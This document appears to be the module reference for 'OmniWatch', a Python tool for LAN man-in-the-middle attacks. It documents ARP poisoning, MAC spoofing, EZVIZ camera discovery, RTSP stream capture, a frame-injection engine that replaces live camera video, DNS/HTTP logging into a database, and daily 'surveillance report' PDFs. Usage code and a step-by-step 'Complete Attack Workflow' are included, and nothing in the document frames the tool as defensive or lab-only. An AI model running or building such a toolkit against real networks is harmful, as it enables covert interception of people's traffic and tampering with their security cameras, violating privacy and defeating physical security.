# OmniWatch Module Reference

## File Structure

```
omniwatch/
├── main.py              # CLI Dashboard (entry point)
├── config.py           # Configuration constants
├── utils.py            # Utility functions
├── discovery.py        # Target discovery engine
├── mitm_engine.py      # MitM operations
├── video_processor.py  # Stream interception
├── analyzer.py         # Traffic analysis
├── reporter.py         # PDF reporting
├── requirements.txt    # Dependencies
├── __init__.py         # Package init
├── README.md           # Main documentation
├── INSTALL.md          # Installation guide
├── MODULE_REF.md       # This file
├── omniwatch.db        # SQLite database (created at runtime)
├── omniwatch.log       # Application logs (created at runtime)
├── reports/            # PDF reports (created at runtime)
└── captures/           # Video frames (created at runtime)
```

## Module Overview

### 1. main.py - Unified CLI Dashboard

**Entry Point:**
```bash
sudo python3 main.py [options]
```

**Key Classes:**
- `OmniWatchDashboard` - Rich-based CLI interface

**Functions:**
- `main()` - Entry point
- `initialize_components()` - Setup all modules
- `start_attack()` - Begin MitM
- `stop_attack()` - End MitM
- `generate_report()` - Create PDF
- `cleanup()` - Graceful shutdown

**Features:**
- Real-time dashboard
- Live target display
- Attack status monitoring
- Activity logging
- Command interface

**Options:**
```bash
--interface eth0       # Specify network interface
--target-ip 192.168.0.100  # Target IP
--auto-start           # Start attack automatically
--dashboard            # Show dashboard (default)
```

---

### 2. config.py - Configuration Module

**Purpose:** Centralized configuration constants

**Key Settings:**
```python
NETWORK_RANGE = "192.168.0.0/24"      # Scan range
GATEWAY_SUFFIX = ".254"                # Gateway ID
SCAN_INTERVAL = 300                    # Re-scan seconds
ARP_PACKET_INTERVAL = 2                # ARP frequency
MAC_SPOOF_ENABLED = True              # Enable MAC spoofing
RTSP_PORT = 554                        # RTSP port
HTTP_SDK_PORT = 8000                   # HTTP port
DB_PATH = "omniwatch.db"               # Database
REPORT_DIR = "reports/"                # Report output
```

**Customization:**
Simply edit values in this file before running

---

### 3. utils.py - Utility Functions

**Key Functions:**

#### System Management
```python
check_root_privileges() -> bool
```
Verify root privileges

#### Command Execution
```python
run_command(command: str, check: bool = True) -> tuple[bool, str]
```
Execute system command safely

#### MAC Spoofing
```python
change_mac_address(interface: str, new_mac: str = None) -> bool
```
Change network interface MAC address

#### IP Forwarding
```python
enable_ip_forwarding() -> bool
disable_ip_forwarding() -> bool
```
Enable/disable packet forwarding

#### Network Utilities
```python
get_network_interface() -> Optional[str]
parse_ipv4_address(ip_str: str) -> bool
mac_to_int(mac: str) -> int
int_to_mac(mac_int: int) -> str
is_ezviz_device(mac: str) -> bool
cleanup()
```

---

### 4. discovery.py - Dynamic Target Discovery

**Key Classes:**

#### NetworkTarget (Dataclass)
```python
@dataclass
class NetworkTarget:
    ip: str
    mac: str
    hostname: Optional[str]
    device_type: str
    ports_open: List[int]
    last_seen: str
```

#### TargetDiscovery
**Methods:**
- `start_discovery()` - Start periodic scanning
- `stop_discovery()` - Stop scanning
- `scan_network()` - Perform immediate scan
- `probe_open_ports(target_ip, ports)` - Probe target ports
- `get_gateway()` - Get gateway target
- `get_camera()` - Get camera target
- `get_all_targets()` - Get all discovered targets
- `get_target_status()` - Get discovery status

**Features:**
- Automatic network scanning
- Gateway identification (.254)
- EZVIZ camera detection (MAC/port)
- Port probing
- DHCP change tracking
- 5-minute re-scan loop

**Usage:**
```python
from discovery import TargetDiscovery

discovery = TargetDiscovery()
discovery.start_discovery()

# Wait for scan
import time
time.sleep(3)

gateway = discovery.get_gateway()
camera = discovery.get_camera()
print(f"Gateway: {gateway.ip}")
print(f"Camera: {camera.ip}")
```

---

### 5. mitm_engine.py - Advanced MitM Engine

**Key Classes:**

#### MitMEngine
**Methods:**
- `prepare_attack()` - Setup MitM (IP forward, MAC spoof)
- `start_poisoning()` - Begin ARP spoofing
- `stop_poisoning()` - Stop attack and restore
- `is_active()` - Check attack status
- `get_status()` - Get detailed status

**Features:**
- Bidirectional ARP poisoning
- Automatic IP forwarding
- MAC address spoofing
- Graceful cleanup
- Re-arping on exit

**Attack Flow:**
```
1. prepare_attack()
   - Enable IP forwarding
   - Change MAC address
   - Resolve target MACs

2. start_poisoning()
   - Send spoofed ARP to target
   - Send spoofed ARP to gateway
   - Maintain every 2 seconds

3. stop_poisoning()
   - Send re-arping packets
   - Restore ARP tables
   - Disable IP forwarding
```

**Usage:**
```python
from mitm_engine import MitMEngine

mitm = MitMEngine(
    gateway_ip="192.168.0.254",
    target_ip="192.168.0.100",
    interface="eth0"
)

if mitm.prepare_attack():
    mitm.start_poisoning()
    # ... perform attack ...
    mitm.stop_poisoning()
```

#### RogueAPEngine (Bonus)
Placeholder for wireless rogue AP functionality

---

### 6. video_processor.py - Stream Interception

**Key Classes:**

#### StreamSniffer
**Methods:**
- `start_sniffing()` - Begin packet capture
- `stop_sniffing()` - Stop capture
- `add_callback(callback)` - Register packet handler
- `get_statistics()` - Get sniffer stats

**Features:**
- Real-time packet sniffing
- RTSP/HTTP port filtering
- Callback system
- Statistics tracking

#### FrameCapture
**Methods:**
- `start_capture()` - Begin frame extraction
- `stop_capture()` - Stop extraction
- `get_statistics()` - Get capture stats

**Features:**
- OpenCV stream reading
- Frame extraction at intervals
- Automatic storage
- JPEG compression

#### VideoInjectionEngine
**Methods:**
- `start_injection()` - Begin injection
- `stop_injection()` - Stop injection
- `inject_frame(target_frame)` - Replace frame
- `get_status()` - Get injection status

**Features:**
- Frame replacement attack
- Image resizing for matching
- Attack status tracking

**Usage:**
```python
from video_processor import FrameCapture, StreamSniffer

sniffer = StreamSniffer("192.168.0.100", "eth0")
sniffer.start_sniffing()

capture = FrameCapture("rtsp://192.168.0.100:554/stream")
capture.start_capture()
```

---

### 7. analyzer.py - Traffic Analysis & Database

**Key Classes:**

#### TrafficDatabase
**Methods:**
- `log_dns_query(timestamp, source_ip, domain)` - Log DNS
- `log_http_traffic(timestamp, src_ip, dst_ip, port)` - Log HTTP
- `log_device(ip, mac, device_type)` - Log device
- `get_dns_queries(hours, limit)` - Retrieve DNS logs
- `get_http_traffic(hours, limit)` - Retrieve HTTP logs
- `get_devices()` - Get all devices
- `get_top_domains(hours, limit)` - Get domain stats
- `cleanup_old_records(retention_days)` - Clean database

**Database Schema:**
```sql
dns_queries - DNS activity
http_traffic - HTTP connections
network_devices - Discovered devices
```

#### TrafficAnalyzer
**Methods:**
- `start_analysis()` - Begin analysis
- `stop_analysis()` - Stop analysis
- `get_statistics()` - Get stats

**Features:**
- Real-time packet analysis
- DNS query logging
- HTTP traffic capture
- Device tracking
- Statistics tracking

**Usage:**
```python
from analyzer import TrafficDatabase, TrafficAnalyzer

db = TrafficDatabase()
analyzer = TrafficAnalyzer("eth0", db)
analyzer.start_analysis()

# Later...
dns_queries = db.get_dns_queries()
top_domains = db.get_top_domains()
```

---

### 8. reporter.py - PDF Reporting

**Key Classes:**

#### PDFReportGenerator
**Methods:**
- `generate_daily_report(...)` - Full surveillance report
- `generate_summary_report(summary)` - Quick summary

**Report Sections:**
1. Executive Summary
2. Network Devices Table
3. Top Visited Domains
4. Recent DNS Queries
5. Recent HTTP Traffic

**Report Output:**
```
omniwatch_report_20240115_143025.pdf
- Professional formatted PDF
- Multi-page layout
- Summary statistics
- Detailed logs
```

**Usage:**
```python
from reporter import PDFReportGenerator
from analyzer import TrafficDatabase

db = TrafficDatabase()
reporter = PDFReportGenerator()

devices = db.get_devices()
dns = db.get_dns_queries()
http = db.get_http_traffic()
domains = db.get_top_domains()

report_path = reporter.generate_daily_report(
    devices, dns, http, domains,
    {'total_devices': len(devices)}
)
```

---

## Data Flow Diagram

```
┌─────────────────────────────────────┐
│      Start OmniWatch (main.py)      │
└──────────────┬──────────────────────┘
               │
       ┌───────▼────────┐
       │ discovery.py   │
       │ Scan network   │
       │ Find targets   │
       └───────┬────────┘
               │
       ┌───────▼──────────┐
       │ mitm_engine.py   │
       │ ARP Poison       │
       │ Forward traffic  │
       └───────┬──────────┘
               │
      ┌────────┴─────────┐
      │                  │
┌─────▼────────┐  ┌─────▼──────────┐
│analyzer.py   │  │video_processor │
│Log traffic   │  │Capture stream  │
│Store DB      │  │Extract frames  │
└─────┬────────┘  └─────┬──────────┘
      │                 │
┌─────▼──────────────────▼──────┐
│      reporter.py               │
│      Generate PDF Report       │
└───────────────────────────────┘
```

## Database Schema Reference

### dns_queries
```sql
CREATE TABLE dns_queries (
    id INTEGER PRIMARY KEY,
    timestamp TEXT NOT NULL,
    source_ip TEXT NOT NULL,
    destination_domain TEXT NOT NULL,
    query_type TEXT,
    response_ip TEXT,
    created_at TIMESTAMP
);
```

### http_traffic
```sql
CREATE TABLE http_traffic (
    id INTEGER PRIMARY KEY,
    timestamp TEXT NOT NULL,
    source_ip TEXT NOT NULL,
    destination_ip TEXT NOT NULL,
    destination_port INTEGER,
    host_header TEXT,
    method TEXT,
    path TEXT,
    user_agent TEXT,
    created_at TIMESTAMP
);
```

### network_devices
```sql
CREATE TABLE network_devices (
    id INTEGER PRIMARY KEY,
    ip_address TEXT UNIQUE NOT NULL,
    mac_address TEXT,
    device_type TEXT,
    first_seen TEXT NOT NULL,
    last_seen TEXT NOT NULL,
    total_packets INTEGER,
    created_at TIMESTAMP
);
```

---

## Common Workflows

### Complete Attack Workflow
```python
# 1. Discover targets
discovery = TargetDiscovery()
discovery.scan_network()

# 2. Prepare MitM
mitm = MitMEngine(gateway.ip, camera.ip, interface)
mitm.prepare_attack()

# 3. Start analysis
db = TrafficDatabase()
analyzer = TrafficAnalyzer(interface, db)
analyzer.start_analysis()

# 4. Begin poisoning
mitm.start_poisoning()

# 5. Monitor...
time.sleep(300)

# 6. Generate report
reporter = PDFReportGenerator()
report = reporter.generate_daily_report(...)

# 7. Stop and cleanup
mitm.stop_poisoning()
analyzer.stop_analysis()
```

### Query Database Directly
```python
from analyzer import TrafficDatabase

db = TrafficDatabase()

# Get all DNS queries
dns = db.get_dns_queries(hours=24)
for q in dns:
    print(f"{q['source_ip']} -> {q['destination_domain']}")

# Get top domains
domains = db.get_top_domains()
for domain, count in domains:
    print(f"{domain}: {count} queries")
```

---

## Troubleshooting Module Issues

### Discovery Issues
```python
# Debug discovery
discovery = TargetDiscovery()
discovery.scan_network()
print(discovery.get_target_status())
```

### MitM Issues
```python
# Check status
print(mitm.get_status())
```

### Database Issues
```python
# Test database
from analyzer import TrafficDatabase
db = TrafficDatabase()
db.log_dns_query("2024-01-15T12:00:00", "192.168.0.50", "example.com")
print(db.get_dns_queries())
```

---

**OmniWatch Module Reference v1.0** - Complete API documentation
